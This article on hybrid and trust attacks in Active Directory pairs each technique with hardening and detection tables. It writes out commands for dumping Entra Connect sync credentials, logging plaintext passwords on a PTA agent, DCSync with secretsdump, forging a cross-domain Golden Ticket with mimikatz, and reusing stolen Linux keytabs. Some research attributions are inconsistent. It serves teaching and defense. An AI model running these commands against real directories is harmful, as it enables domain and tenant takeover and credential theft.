---
title: "Advanced AD — Hybrid and Trusts (Entra ID, Forests, and Linux Integration)"
description: "Entra Connect, PHS/PTA, the AZUREADSSOACC$ Silver Ticket, child-to-parent SID History and krbtgt inter-realm Golden Tickets, SSSD/Realmd keytabs, and Samba AD — hybrid and trust attacks organized by conditions, commands, hardening, and detection."
tags:
  - ActiveDirectory
  - EntraID
  - AzureAD
  - Trust
  - Forest
  - Linux
  - SSSD
  - Samba
  - OSCP
---

> [!warning] Practice only in authorized environments
> Entra Connect (formerly Azure AD Connect) servers, forest trust keys, and Linux keytabs are
> **assets that can put the privileges of an entire domain or forest in your hands**. Many of the techniques below
> affect **both the on-premises side and the cloud tenant** the moment they are executed, and SID History/Extra SIDs tend to
> leave a **state that is hard to trace after the fact**. In environments that are not labs, agree on
> **"what you changed, when you will revert it, and who rolls it back"** before you start the engagement, and record in your report every ACE and attribute you changed,
> every ticket issued, every SID injected, and every Entra object created. Entra tenant attacks often
> affect **MS user data**, so do not perform them unless **explicit Entra authorization** is in your red-team scope.

> [!summary] ⏱️ 5-Second Key Summary
> - **One-line analogy**: Hybrid AD is **"a collection of bridges built between the on-prem castle and the cloud castle"**. The Entra Connect server is the **central pillar** of those bridges, the krbtgt inter-realm key of a forest trust is **the secret key of the passage under the bridge**, and a Linux keytab is **a duplicate key kept in the gatekeeper's office**. Shake any one of them and both castles open.
> - **Core principle**: ① **Entra Connect** holds two synchronization accounts (**the MSOL_\* AD DS Connector account = holds replication rights when PHS is used**, **the Sync_\* or On-Premises Directory Synchronization Account = cloud write rights**), so it is **a Tier-0 asset where a single host holds privileges on both sides**. ② **Seamless SSO** creates an `AZUREADSSOACC$` computer account in the domain, and its NT hash becomes **the Kerberos service key for the entire tenant**. ③ The classic path from a child domain to the parent and the whole forest is **`krbtgt` inter-realm key extraction → Golden Ticket + SID History (519 Enterprise Admins)**. ④ Linux + AD stores the machine account hash in **SSSD/Realmd → `/etc/krb5.keytab`**, so **one file determines the identity of the whole machine**.
> - **Easy to miss**: ① **Password Hash Sync (PHS) does not send plaintext or NT hashes to the cloud as-is**, but the AD DS Connector for PHS needs replication rights, so the core risk is that stealing that account leads to on-prem DCSync. ② **Pass-through Authentication (PTA) agents** perform **password verification in the on-prem→cloud direction**, so compromising an agent host enables **plaintext password interception** (Shawn Jones/CyberArk research). ③ **The AZUREADSSOACC$ password is not rotated automatically by default, and Microsoft recommends a 30-day rollover**. ④ Many organizations **"believe SID filtering is on by default" for forest trusts**, but **bidirectional Parent↔Child intra-forest trusts have SID filtering off by default**. ⑤ The default mode of an SSSD keytab is `640`, but **applications often open it wider**.
> - **Root measures**: **Tier-0 separation of Entra Connect servers + periodic rotation of the AZUREADSSOACC$ password + enabling SID filtering on forest trusts + automating the krbtgt double reset + access control on Linux keytabs (0600) + hybrid Conditional Access + enforcing device compliance + automatic blocking of risky sign-ins with Entra ID Protection**.

[[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|Advanced AD — A Complete Guide to ACL Privilege Chains and DCSync]], [[Advanced AD - A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks|Advanced AD — A Complete Guide to Kerberos Ticket Forgery and Delegation Attacks]], [[Advanced AD - A Complete Guide to AD CS Certificate Attacks|Advanced AD — A Complete Guide to AD CS Certificate Attacks]], [[Advanced AD - Understanding and Defending Against Forced Authentication and Relay|Advanced AD — Understanding and Defending Against Forced Authentication and Relay]], and [[Advanced AD - Attacking Internal Servers (SCCM, MSSQL, WSUS and Exchange)|Advanced AD — Attacking Internal Servers (SCCM, MSSQL, WSUS, and Exchange)]] covered attack chains **inside a single forest**; this post organizes attacks that cross **forest boundaries and cloud/Linux boundaries**. For basic trust concepts, see [[AD Architecture Basics Before the Attack Chain - Kerberos, NTLM, DACL-ACE, GPO-SYSVOL and Domain Trusts|AD Architecture Basics Before the Attack Chain — Kerberos, NTLM, DACL/ACE, GPO/SYSVOL, and Domain Trusts]].

All commands are generalized with placeholders (`<child>`, `<parent>`, `<tenant>`, `<domain>`), the example domains are on-prem `corp.local` (parent) / `dev.corp.local` (child), the Entra tenant is `example.onmicrosoft.com`, and the IPs are the private `10.0.0.0/24`. **This PC cannot run forest labs, Entra tenants, or SSSD-integrated machines, so the tool options and syntax follow official READMEs, Microsoft Learn, and research papers, and the execution results themselves are unverified**. Re-check each tool's actual options with `-h` or the repository README. Reproduction is done in the public labs in §7 "Lab environments".

---

## Hybrid and trust attacks at a glance

| Attack axis | Representative technique | Requirements | What you gain | Defense point to cut |
|---|---|---|---|---|
| **Entra Connect** | Server local admin → MSOL hash extraction | Local admin on the sync host | On-prem DCSync | Tier-0 the Entra Connect server |
| **Seamless SSO** | `AZUREADSSOACC$` NT hash → Silver Ticket (Azure) | On-prem DCSync | Impersonate any user tenant-wide | Password rotation, re-review Seamless SSO |
| **PTA** | Compromise the PTA agent host | Local admin on the agent server | Intercept user plaintext passwords | Tier-0 the agent host, EDR |
| **PHS paradox** | Steal the AD DS Connector → DCSync | PHS MSOL account credentials | Every on-prem user NT hash | Least privilege for the Connector, MFA |
| **Forest child→parent** | `krbtgt` inter-realm key extraction + SID History | Enterprise Admin level in the child domain | Parent/forest-wide Golden Ticket | SID filtering (SIDHistory disallowed) |
| **External trust** | SID injection from the other domain | Two-way trust + SID filtering off | Use privileged ACLs in the other domain | SID filtering ON, Quarantined trust |
| **SID History insertion** | DSInternals·mimikatz lsadump::dcsync→lsadump::lsa | Access to DCs in both domains | Privileges similar to 519/512 membership on the parent side | AdminSDHolder auditing, restrict SIDHistory use |
| **Linux + AD** | `/etc/krb5.keytab` extraction | Local root on the Linux host | Machine account hash → Silver Ticket | `chmod 600`, `chattr +i` |
| **Samba AD** | `--rid-base` collision, Samba DRS replication rights | Admin of the Samba AD member | Replicate the security database | Keep Samba 4 up to date |
| **Entra attack reconnaissance** | ROADrecon/AADInternals enumeration | Valid Entra user token | Map tenant users, apps, roles, and Conditional Access | Entra logs + abnormal token alerts |

> [!important] The misconception that "with cloud, on-prem attacks matter less"
> The **attack cost structure in hybrid environments is the opposite**. Once you hold an on-prem DC, **trust that propagates automatically toward Entra (synchronization, SSO, federation)** exists, and when the Entra Connect server is breached, you lose **both on-prem DCSync and Entra tenant writes** at the same time. The right view is not "the cloud castle and the on-prem castle backup each other" but **"they become each other's attack surface"**.

---
## 1. Entra ID hybrid — why Entra Connect is Tier-0

### 1.1 The two credentials of the Entra Connect server

Entra Connect (formerly Azure AD Connect; renamed to Microsoft Entra Connect Sync since late 2023) creates two kinds of privileged accounts when installed.

| Account | Where it is stored | Privileges it holds |
|---|---|---|
| **MSOL_\<random\>** (AD DS Connector account) | Stored encrypted in the Entra Connect DB | **When PHS is used** `Replicate Directory Changes`·`... All`; otherwise least privilege per feature |
| **Sync_\<hostname\>_\<random\>** (Directory Synchronization Accounts of the Entra tenant) | Entra tenant | **Directory Synchronization Accounts** role — directory writes |
| **Entra Connector setup/service account** | Local service LSA | Runs the Sync engine |

Some unofficial posts call these account groups `DSSyncOps`/`DSyncOps`, but Microsoft's official names are **AD DS Connector account**, **ADSync service account**, and **Microsoft Entra Connector account**. This post uses only the verifiable official names and the `MSOL_`·`Sync_` prefixes.

**Conclusion**: In a typical installation with PHS enabled, the Entra Connect server holds **on-prem DCSync + cloud synchronization writes** on a single host. For installations that do not use PHS, check the actual ACL of the MSOL account and remove unnecessary replication rights. Microsoft's official guide also classifies this server as a **Tier-0 asset** ([Microsoft Learn — Microsoft Entra Connect Sync: Accounts and permissions used](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions)).

### 1.2 MSOL hash extraction

Once you have local admin on the Entra Connect server, you can decrypt the **MSOL plaintext credentials encrypted with DPAPI** in LocalDB (default `Microsoft::ADSync::ADSyncServer`). Public tools:

| Tool | Role | Repository |
|---|---|---|
| **AADInternals** `Get-AADIntSyncCredentials` | Decrypts MSOL + Sync_ account credentials from Entra Connect LocalDB | <https://github.com/Gerenios/AADInternals> |
| **ADSyncDecrypt** (Fox-IT) | Independent implementation for the same purpose | <https://github.com/fox-it/adconnectdump> |
| **adconnectdump** | Dumps credentials from the service host | Same as above |

```powershell
# AADInternals: run as local admin on the Entra Connect server
Install-Module AADInternals
Import-Module AADInternals
Get-AADIntSyncCredentials
```

If a plaintext MSOL account comes out, and **that account actually has PHS replication rights**, you can attach to the DC with `impacket-secretsdump` and perform DCSync. This is a common path in Express/PHS installations, but it is not a privilege that applies unconditionally to every Entra Connect deployment. First check the AD ACL and the synchronization features currently in use.

### 1.3 PHS vs PTA vs Federation — attack touchpoints

| Authentication mode | How it works | Attack touchpoint |
|---|---|---|
| **Password Hash Sync (PHS)** | Re-hashes (**PBKDF2**) the on-prem NTHash and stores it in Entra | On-prem DCSync → **on-prem NTHash reuse attacks** are possible, but Entra logins go through PBKDF2 post-processing so they cannot be reused; however, if **plaintext cracking** succeeds, it can also be reused in Entra |
| **Pass-through Authentication (PTA)** | The PTA agent **sends verification requests to the on-prem DC** for Entra requests | Local admin on the PTA agent host → **intercepting every user's plaintext password** (Xpn/CyberArk research) |
| **Federation (ADFS)** | The ADFS server issues SAML tokens | Stealing the ADFS token signing key → **Golden SAML** ([CyberArk research](https://www.cyberark.com/resources/threat-research-blog/golden-saml-newly-discovered-attack-technique-forges-authentication-to-cloud-apps)) |

**PTA agent attack**: `Install-AADIntPTASpy` in `AADInternals` loads a DLL into the PTA agent process with local admin rights and **logs the plaintext of authentication requests**. Official description: <https://aadinternals.com/aadinternals/#install-aadintptaspy>.

```powershell
# As local admin on the agent host (only in authorized labs)
Install-AADIntPTASpy
# After that, the username and password of every PTA authentication request are logged to %ProgramData%\AADInternals\PTASpy.csv
```

### 1.4 Seamless SSO — `AZUREADSSOACC$` Silver Ticket

When Seamless SSO is enabled, a **`AZUREADSSOACC$` computer account** is created in the on-prem AD, and the **NT hash of this account is used as the Kerberos token signing key**. If you extract this hash with domain admin or DCSync rights, you can issue **a Kerberos token valid for Entra under an arbitrary username**.

```bash
# Extract the NT hash (requires access to the DC)
impacket-secretsdump -just-dc-user 'AZUREADSSOACC$' corp.local/<user>:'<pw>'@<dc>

# Issue a Silver Ticket for an arbitrary user with AADInternals (e.g. alice@example.onmicrosoft.com)
Open-AADIntOffice365Portal -Hash <NTLM_HASH> -UserName alice@example.onmicrosoft.com
```

- Important point — **the password of this account is not rotated automatically**. Microsoft's [Seamless SSO — Frequently asked questions](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/how-to-connect-sso-faq) recommends rolling over the Kerberos decryption keys **every 30 days** with PowerShell.

### 1.5 Device Code Phishing (principles only)

The **Device Code Flow** is an auxiliary flow of OAuth 2.0 in which a user on a public terminal receives a code fragment (`ABC123XY`) and enters it in the browser of another device to log in. If an attacker lures the user into handing over this code by phishing mail/chat, they receive **the user token (Access + Refresh)**. Reproduction is prohibited (phishing of production users) — this section covers only the principle and the defense.

**Defense**: **"Block Device Code Flow"** with [Conditional Access](https://learn.microsoft.com/en-us/entra/identity/conditional-access/overview) + **device compliance** + **enforced MFA**.

### 1.6 Entra attack reconnaissance tools

| Tool | Use | Repository |
|---|---|---|
| **AADInternals** | Credential extraction, token manipulation, and Entra tenant attacks in general | <https://github.com/Gerenios/AADInternals> |
| **ROADtools (ROADrecon, ROADtx)** | Entra tenant graph enumeration and offline analysis | <https://github.com/dirkjanm/ROADtools> |
| **GraphRunner** | MS Graph-centric red team automation | <https://github.com/dafthack/GraphRunner> |
| **MicroBurst** | Azure/Entra integrated attack modules | <https://github.com/NetSPI/MicroBurst> |

```bash
# ROADrecon basic enumeration
roadrecon auth -u user@example.onmicrosoft.com -p '<pw>'
roadrecon gather
roadrecon gui    # local Flask UI
```

### 1.7 Hardening

| Area | Measure |
|---|---|
| Entra Connect server | **Tier-0**. Manage only from a PAW, separate local admin, EDR always on, disk encryption |
| MSOL/Sync accounts | Periodic password rotation, shrink the list of Local Admins who own the relevant password |
| Seamless SSO | **Disable** it if not needed in production; if used, **rotate `AZUREADSSOACC$` every 30 days** |
| PTA agent | Tier-0 host, no coexistence with other roles, EDR, dedicated management PAW |
| Conditional Access | **Always enforce MFA**, device compliance, region restrictions, block risky sign-ins |
| Logs | Entra Sign-in logs + Audit logs → send to SIEM, enable Entra ID Protection |

### 1.8 Detection

| Signal | Log | Pattern |
|---|---|---|
| Abnormal MSOL use | On-prem Security 4662, DC Audit | The MSOL account performs a **console logon**, or **DRSUAPI** calls from a host that is not a DC |
| AZUREADSSOACC$ ticket | On-prem 4769 | **Ticket encryption type mismatch** (RC4), abnormal client IP |
| Device Code Flow | Entra Sign-in | `AuthenticationMethod=deviceCode`, abnormal IP/time |
| Risky sign-in | Entra ID Protection risk detections | Anonymous IP, unfamiliar login attributes, abnormal tokens, CA block results |
| ROADrecon collection | Entra Sign-in + Audit | Bulk queries of Graph `directoryObjects` |
| PTA agent manipulation | Windows Security 4688, Sysmon | DLL load into `AzureADConnectAuthenticationAgentService.exe` / Install-AADIntPTASpy invocation |
| Hybrid trust changes | Entra Audit | Cross-tenant access, federation, and domain authentication setting changes, Directory Synchronization Accounts activity |

### 1.9 Sources (Entra ID hybrid)

- Microsoft Learn — [Microsoft Entra Connect Sync: Accounts and permissions](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions), [Seamless SSO FAQ](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/how-to-connect-sso-faq), [Hybrid Identity Design](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/plan-hybrid-identity-design-considerations-overview)
- Nestori Syynimaa — [AADInternals](https://github.com/Gerenios/AADInternals), [aadinternals.com](https://aadinternals.com)
- dirkjanm — [ROADtools](https://github.com/dirkjanm/ROADtools), [blog: Entra ID attacks](https://dirkjanm.io/)
- CyberArk Labs — [Golden SAML research](https://www.cyberark.com/resources/threat-research-blog/golden-saml-newly-discovered-attack-technique-forges-authentication-to-cloud-apps), [PTA interception research](https://www.cyberark.com/resources/threat-research-blog/azure-active-directory-pass-through-authentication-flaws)
- dafthack — [GraphRunner](https://github.com/dafthack/GraphRunner)
- Fox-IT — [adconnectdump](https://github.com/fox-it/adconnectdump)

---
## 2. Forest trusts — from a child domain to the enterprise

### 2.1 Trust directions and the "attackability" table

| Trust type | Direction | SID filtering default | Conditions for the attack to work |
|---|---|---|---|
| **Parent↔Child (intra-forest)** | Two-way | **Off** (full trust within the same forest) | Child to parent — SID History/Extra SID usable |
| **Tree-root (intra-forest)** | Two-way | Off | Same as above |
| **External trust** | One-way or two-way | **On** | In certain environments `/sidhistory` must be disabled |
| **Forest trust** | One-way or two-way | On (SID filtering + optional quarantine) | Cases exist where **"Enable SID History"** was enabled manually |
| **Shortcut trust** | Two-way | Off (intra-forest) | Same as above |
| **Realm trust (MIT KDC)** | Two-way | — | krbtgt key sharing between realms |

- Microsoft official: [Security considerations for trusts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/security-considerations-for-trusts).

### 2.2 The classic child→parent route: the krbtgt inter-realm key

Even without Enterprise Admins in the child domain, DCSync rights in the child domain alone are enough to extract **the inter-realm key pair with the parent (`krbtgt` + trust key)**. With that key you can issue **parent-domain TGS tickets** arbitrarily (a cross-trust variant of the Silver Ticket technique), or build a **Golden Ticket** carrying SID History and act as a member of Enterprise Admins in the parent domain.

```bash
# Extract the child domain's krbtgt + trust key (DCSync required)
impacket-secretsdump -just-dc-ntlm 'DEV\<user>':'<pw>'@<child-dc>
# From this result, note the hashes of `krbtgt` + `DEV$`

# Forge a TGT with mimikatz (aiming at parent Enterprise Admins-equivalent rights)
# Child domain SID = S-1-5-21-A1-A2-A3
# Parent domain SID = S-1-5-21-B1-B2-B3
# Enterprise Admins RID = 519
mimikatz # kerberos::golden /domain:dev.corp.local \
          /sid:S-1-5-21-A1-A2-A3 \
          /sids:S-1-5-21-B1-B2-B3-519 \
          /rc4:<child_krbtgt_hash> \
          /user:Administrator /id:500 /groups:513 \
          /ptt
# Then attempt DCSync from the parent domain DC (works on intra-forest trusts with SID filtering off)
impacket-secretsdump -no-pass -k 'corp.local/Administrator'@<parent-dc>
```

- Reference: [harmj0y — The Trustpocalypse](https://blog.harmj0y.net/redteaming/domain-trusts-were-not-done-yet/), [adsecurity.org — Trust and Golden Tickets](https://adsecurity.org/?p=1588).
- **Always verify before reproducing**: the parent domain's SID filtering state (`netdom trust /quarantine`, `Get-ADTrust`). The SID History technique only works when it is off.

### 2.3 Trust key extraction — the trust account in `secretsdump`

The current Impacket `secretsdump` **has no option called `--trust`**. The `secretsdump trust` expression in old notes should be read as "dump the trust account secrets from the DC's NTDS/LSA". With DCSync rights, either specify the trust account under the other domain's name (an object like `CORP$`), or find that object in the `-just-dc` results.

```bash
# DCSync only the trust account (check the real name first with Get-ADTrust/LDAP)
impacket-secretsdump -just-dc-user 'CORP$' \
  'dev.corp.local/<user>':'<pw>'@<child-dc>

# Or check the NT key of `corp.local$`/`CORP$` in the full DCSync results
impacket-secretsdump -just-dc \
  'dev.corp.local/<user>':'<pw>'@<child-dc>
```

Microsoft official guide: [Kerberos trust keys and inter-realm keys](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-ds-trust-restore-overview).

### 2.4 Cross-forest Golden Ticket

SID filtering is enabled by default on forest trusts, so **a simple SID History injection does not work**, but on forests where the **"Enable SIDHistory on Trust"** option has been enabled, **tickets carrying Extra SIDs pass through**. The attacker holds the krbtgt or trust key on both sides of the trust and **includes the other forest's Enterprise Admins SID** in the ExtraSID.

```powershell
# Check the SID filtering state (on both forests)
Get-ADTrust -Filter * | Select Name, TrustType, Direction, SIDFilteringQuarantined, SIDFilteringForestAware

# netdom
netdom trust corp.local /domain:partner.corp.local /Quarantine  # query the current setting
```

**Combined vector** (linked with the ACL post §12): if the attacker obtains **the other forest's ACL** (write access to Enterprise Admins, Schema Admins), they can open an ACE chain in the other forest regardless of the trust.

### 2.5 Common errors table

| Message | Cause | Fix |
|---|---|---|
| `KDC_ERR_WRONG_REALM` | Wrong realm specified in an inter-realm ticket | Keep the Golden Ticket's `/domain` as the child, and only the SID as the parent |
| `KRB_AP_ERR_MODIFIED` | Trust key/krbtgt hash mismatch | Key rotation occurred — re-dump required |
| `The trust relationship between this workstation and the primary domain failed` | Trust account password rotation | Rejoin or rebuild with `netdom trust` |
| `SeTokenPrivilege_LogonServer`-type access denied | Extra SIDs are discarded while SID filtering is on | The attack cannot work depending on the setting — normal behavior |

### 2.6 Hardening

| Area | Measure |
|---|---|
| intra-forest | Accept that **the security boundary is the entire forest** — strengthen the trust boundary between Tier-0 accounts and child domain administrators (a dedicated administrative forest: Red Forest/ESAE) |
| forest trust | **Enforce SID filtering** (`netdom trust /EnableSidHistory:no`), apply Selective Authentication (`/SelectiveAuth:yes`) |
| Trust keys | **Periodic reset** of the trust secret (management tools such as `netdom trust <trusting domain> /domain:<trusted domain> /reset`) |
| Auditing | Audit `Set-ADDomain`·`Set-ADForest`·`netdom trust` changes, alert on new trust creation |
| krbtgt | **Automate the double reset** (Microsoft [krbtgt reset script](https://aka.ms/krbtgt)), on both child and parent |

### 2.7 Detection

| Signal | Log | Pattern |
|---|---|---|
| Abnormal inter-realm TGS | 4769 | Service ticket requests using a TGT issued by **a different realm**, downgrade to encryption type RC4 |
| krbtgt password change | 4723/4724 | Changes outside the operational change window |
| SID History setting | **4765/4766**, 4738/5136 | SID History addition success/failure and `sIDHistory` changes on user objects |
| New/changed trusts | 4706/4707/4716 | **New trusted domain/change/removal** inconsistent with change management |

- Reference: [Microsoft Learn — AD DS audit categories](https://learn.microsoft.com/en-us/windows/security/threat-protection/auditing/advanced-security-audit-policy-settings).

### 2.8 Sources (forest trusts)

- Microsoft Learn — [Security considerations for trusts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/security-considerations-for-trusts), [AD DS trust restore](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-ds-trust-restore-overview), [krbtgt reset tool](https://github.com/microsoft/New-KrbtgtKeys.ps1)
- Will Schroeder & Lee Chagolla-Christensen — ["An ACE Up The Sleeve: Designing Active Directory DACL Backdoors"](https://posts.specterops.io/an-ace-up-the-sleeve-designing-active-directory-dacl-backdoors-5c7fd3f7f38) (Black Hat 2017 whitepaper)
- Sean Metcalf — [adsecurity.org trust/Golden Ticket series](https://adsecurity.org/?p=1588)
- harmj0y — [Trustpocalypse blog](https://blog.harmj0y.net/redteaming/domain-trusts-were-not-done-yet/)
- Benjamin Delpy — [mimikatz Wiki — kerberos::golden](https://github.com/gentilkiwi/mimikatz/wiki)
- Fortra — [Impacket secretsdump](https://github.com/fortra/impacket)

---
## 3. Linux + AD integration — keytabs and Samba AD

### 3.1 The SSSD / Realmd join flow

The typical flow for joining a Linux host to an AD domain uses `realmd` or a manual `net ads join` to create a **machine account** (`HOSTNAME$`), and stores that machine account's **AES256-CTS-HMAC-SHA1-96 key in `/etc/krb5.keytab`**. SSSD performs Kerberos exchanges with this key during user authentication.

```bash
# Join (RHEL/Rocky, etc.)
realm discover corp.local
realm join --user=<admin>@CORP.LOCAL corp.local

# Check the keytab
klist -kte /etc/krb5.keytab
```

The `klist -kte` output shows the **KVNO** and **encryption type** of each entry. This file is **equivalent to the machine account password**.

### 3.2 keytab extraction attacks

| Condition | Impact |
|---|---|
| Local root on the host | Copy `/etc/krb5.keytab` and **request a TGT as that machine account**, then access with that account's rights |
| Application-specific keytab | Keytab files per service such as Apache mod_auth_kerb, PostgreSQL GSSAPI, etc. — often opened with `640` or wider permissions |
| Possession of a keytab file | Request a normal TGT from the KDC with `kinit -k -t ...`; if the key was extracted separately, use `impacket-getTGT -aesKey` |

```bash
# Request a normal TGT from the KDC with a keytab collected on the attacker host
export KRB5CCNAME=/tmp/host.ccache
kinit -k -t ./krb5.keytab 'HOSTNAME$@CORP.LOCAL'

# Use the issued ccache to verify only the "SMB access originally allowed for the machine account"
impacket-smbclient -k -no-pass 'corp.local/HOSTNAME$'@filesrv.corp.local
```

**A leaked machine account key does not let you impersonate an arbitrary user or use every SPN on other servers.** The basic effect is authenticating as that machine account, and privilege escalation only continues when there is **a separate misconfiguration** such as RBCD, ACL, or group membership. The list of SPNs tied to the computer account, such as `host/`, `cifs/`, and `HTTP/`, can be checked over LDAP.

### 3.3 SMB share integrated authentication and credential storage on AD-joined Linux

- **`/var/lib/sss/db/`**: the SSSD cache. With `cache_credentials = true`, verification material for offline authentication is stored. It cannot be reused as-is like an NT hash and requires analysis per version and configuration, but the file leak itself should be treated as **a credential material leak**.
- **`/etc/sssd/sssd.conf`**: stores LDAP/AD server information at join time. It does not store passwords, but it has reconnaissance value — which domain it is joined to, which OU it is in, and so on.
- **Samba share credentials**: with `smbclient -k` or `mount -t cifs ... -o sec=krb5`, keytab-based Kerberos applies. If the **shared ccache setting** (`KRB5CCNAME`) is somewhere the group can access, **session ticket theft** is possible.

### 3.4 Samba AD (POC/small environments) specifics

Samba 4 can act as an AD DC. It is generally used in test/small environments and has management specifics.

| Area | Caution |
|---|---|
| Replication protocol | DRSUAPI compatible — **DCSync possible** with Impacket `secretsdump` |
| SYSVOL | Subtly different from the standard Windows implementation, so watch GPO compatibility |
| Credential storage | Machine account secrets stored in `secrets.tdb` — access control on the path is essential |
| Version | Many past CVEs (e.g. CVE-2020-1472 Zerologon also affects Samba AD) → keep it up to date |

- Samba security notices: <https://www.samba.org/samba/history/security.html>.

### 3.5 Common errors table

| Message | Cause | Fix |
|---|---|---|
| `Preauthentication failed while getting initial credentials` | Key KVNO mismatch or time skew >5 minutes | `chronyd` synchronization, verbose with `kinit -V` |
| `KDC has no support for encryption type` | Requesting AES only on a domain where AES is disabled | Adjust `permitted_enctypes` in `/etc/krb5.conf` |
| `cifs_mount failed w/return code = -13` | Insufficient ccache access rights or SMB signing required | Check the valid ticket with `klist`, check kernel module load state |
| `net ads join` failure | DNS not configured beforehand | Point the nameserver in `/etc/resolv.conf` at the DC |

### 3.6 Hardening

| Area | Measure |
|---|---|
| keytab access | `/etc/krb5.keytab` **`chmod 600 root:root`**, SELinux/AppArmor confinement |
| Application keytabs | Owned by the service user + 600, separate chown |
| SSSD cache | `cache_credentials = false` or a short TTL, keep the cache directory `/var/lib/sss/db` at `0700` |
| ccache | Shared-memory or file-based ccache as `KEYRING:persistent:%{uid}` — separated per session |
| Machine accounts | Prefer AES; apply RC4 disablement stepwise after verifying domain compatibility |
| Patching | Keep Samba AD especially up to date — CVE publication frequency is high |
| Logs | Collect `/var/log/sssd/` and `/var/log/krb5kdc.log` centrally |

### 3.7 Detection

| Signal | Log | Pattern |
|---|---|---|
| keytab used from an external host | DC 4769 | **A machine account TGS request comes from an IP other than that machine's IP** |
| Abnormal kinit | `/var/log/krb5kdc.log` | Requests from abnormal regions for the same principal |
| SSSD cache access | `/var/log/audit/audit.log` (auditd) | Access to `/var/lib/sss/db/` by **non-root** |
| Samba AD DCSync | Samba logs (`/var/log/samba/`) | `DsReplicaSync` call pattern |

### 3.8 Sources (Linux + AD)

- Red Hat — [Integrating RHEL with Microsoft AD using SSSD](https://access.redhat.com/documentation/en-us/red_hat_enterprise_linux/8/html/integrating_rhel_systems_directly_with_windows_active_directory/)
- MIT Kerberos — [Configuration keytab](https://web.mit.edu/kerberos/krb5-latest/doc/admin/host_config.html)
- Samba Team — [Samba AD DC documentation](https://wiki.samba.org/index.php/Setting_up_Samba_as_an_Active_Directory_Domain_Controller), [Samba Security History](https://www.samba.org/samba/history/security.html)
- Fortra — [Impacket keytab/ticketer/getTGT](https://github.com/fortra/impacket)
- Fedora Project — [SSSD documentation](https://sssd.io/docs)

---
## 4. JEA · AdminSDHolder · protected group interaction

**Just Enough Administration (JEA)** is a Windows feature that turns PowerShell remoting into **a limited set of functions + a limited logon-role account**. Points where JEA comes into play from the hybrid/trust attack side:

1. If the path from **admin PAW → production servers** is unified through JEA endpoints, **the effect of reducing plaintext and token exposure in large-scale remote management** is significant.
2. Give the virtual accounts and gMSAs used by JEA endpoints only the resource rights they need, and **do not grant membership in protected groups like Domain Admins for convenience**. JEA is a control that shrinks the command surface; Protected Users and AdminSDHolder are separate axes.
3. From a red team perspective, JEA endpoints have **a narrow set of "callable cmdlets", but those cmdlets often perform privileged operations**. Map them with `Get-PSSessionConfiguration` and `Get-PSSessionCapability -ConfigurationName <name>`.

**AdminSDHolder interaction**: SDProp re-applies the security descriptor of the `AdminSDHolder` object to protected user and group objects roughly every 60 minutes. **Adding one ACE to a protected group object does not mean that ACE propagates to all of its members.** Persistence-oriented attacks modify the DACL of `CN=AdminSDHolder,CN=System,...` itself, and configurations that put Entra Connect accounts into protected groups only add unnecessary Tier-0 rights to the synchronization feature. For detailed ACE monitoring, see the [[Advanced AD - A Complete Guide to ACL Privilege Chains and DCSync|ACL post]] §12.

---

## 5. Common errors and common pitfalls

| Situation | Common error | Cause/fix |
|---|---|---|
| Entra Connect LocalDB read failure | `Access denied` | Not local admin, or EDR blocks LocalDB access — re-check local admin on the host |
| AADInternals refuses to create a Seamless SSO token | `Invalid audience` | Tenant ID/domain mismatch — re-check with `Get-AADIntTenantID` |
| Forest Golden Ticket does not pass | `KDC_ERR_POLICY` | SID filtering enabled — the attack cannot work by configuration |
| User logons fail during the krbtgt double reset | Mass `KRB_AP_ERR_MODIFIED` | Temporary — the Microsoft script's **wait 10 hours after the first reset** guideline was not followed |
| Linux cannot join AD | DNS/time synchronization | `chronyd` + DC NTP, point `resolv.conf` at the DC |
| ROADrecon collection fails | Token scope too narrow | Re-issue a broader-scope token with `roadtx interactiveauth` |
| secretsdump fails against Samba AD | Service binding issue | Specify `--target-ip`, check Samba version compatibility |

---

## 6. Hybrid and trust defense checklist

- [ ] Classify Entra Connect servers as **Tier-0**, PAW-only, EDR always on.
- [ ] Automate the MSOL/Sync account rotation cycle (90 days or less).
- [ ] If Seamless SSO is in use, **rotate the AZUREADSSOACC$ Kerberos keys every 30 days**.
- [ ] **MFA + Conditional Access** for every hybrid user.
- [ ] **Block Device Code Flow with Conditional Access, or explicitly define block exceptions**.
- [ ] **Enable SID filtering** on forest trusts (`netdom trust /EnableSidHistory:no`).
- [ ] Run the `krbtgt` **double-reset script** periodically (on both child and parent).
- [ ] External trusts in **quarantine mode (`/Quarantine:yes`)**.
- [ ] Linux keytabs at **0600**, application keytabs separated and owner-only.
- [ ] Keep Samba AD on the **latest patches**, access control on `secrets.tdb`.
- [ ] Entra ID Sign-in/Audit logs → SIEM, enable Entra ID Protection.
- [ ] Alerts for protected group/AdminSDHolder changes, alerts for Entra role changes.

---
## 7. Lab environments (public labs)

| Environment | Techniques covered | Notes |
|---|---|---|
| [GOAD](https://github.com/Orange-Cyberdefense/GOAD) — Site2 (the second forest) | Forest trusts, child→parent chain | The full GOAD edition includes the second forest |
| [GOAD-Light](https://github.com/Orange-Cyberdefense/GOAD) | Reduced edition, intra-forest child domain | — |
| [HTB — Multimaster](https://www.hackthebox.com/machines/Multimaster) | Trust + SQLi → AD | Retired machine |
| [HTB — Forest](https://www.hackthebox.com/machines/Forest) | AS-REP → ACL → DCSync (based on a single-forest chain) | Retired machine |
| [HTB — Resolute](https://www.hackthebox.com/machines/Resolute) | AD user pivot + DnsAdmins | Retired machine |
| [HTB — Fuse](https://www.hackthebox.com/machines/Fuse) | Printer log exposure → user password guessing | Retired machine, small lab |
| [Microsoft Learn — Identity learning path](https://learn.microsoft.com/en-us/training/paths/implement-manage-identity-access/) | Entra concepts and configuration procedures | **The hosted Learn Sandbox has ended as of 2026** ([official FAQ](https://learn.microsoft.com/en-us/training/support/faq?pivots=sandbox)); a personal subscription is required |
